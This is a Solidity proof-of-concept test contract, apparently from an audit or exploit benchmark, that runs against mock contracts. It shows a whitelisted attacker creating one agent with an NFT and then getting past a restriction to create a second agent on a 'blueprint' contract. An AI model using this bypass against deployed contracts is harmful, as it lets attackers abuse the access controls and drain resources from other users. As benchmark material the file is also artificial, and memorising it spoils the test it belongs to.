// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L00_r1 is ExhibitHarness {
    address private attacker;
    MockERC721 private nft;
    string private constant PROPOSAL = "proposal";
    string private constant SERVER_URL = "app.crestal.network";

    function _setup() private {
        attacker = address(0xA11CE);
        nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        _attacker(attacker);
    }

    function _firstAgent() private returns (bytes32) {
        vm.prank(attacker);
        return blueprint.createAgentWithNFT(bytes32(uint256(1)), PROPOSAL, address(0), SERVER_URL, 1);
    }

    function _secondAgentViaBypass() private returns (bool) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(2)),
            PROPOSAL,
            address(0),
            SERVER_URL,
            2
        );

        vm.prank(attacker);
        return _bypass("whitelistedUserCreatesSecondAgentViaNFT", address(blueprint), data);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        bytes32 req1 = _firstAgent();
        assertTrue(req1 != bytes32(0), "first agent not created");

        bool ok = _secondAgentViaBypass();
        assertTrue(ok, "bypass failed");

        bytes32 req2 = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(req2 != bytes32(0) && req2 != req1, "second agent not created");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed");
    }
}
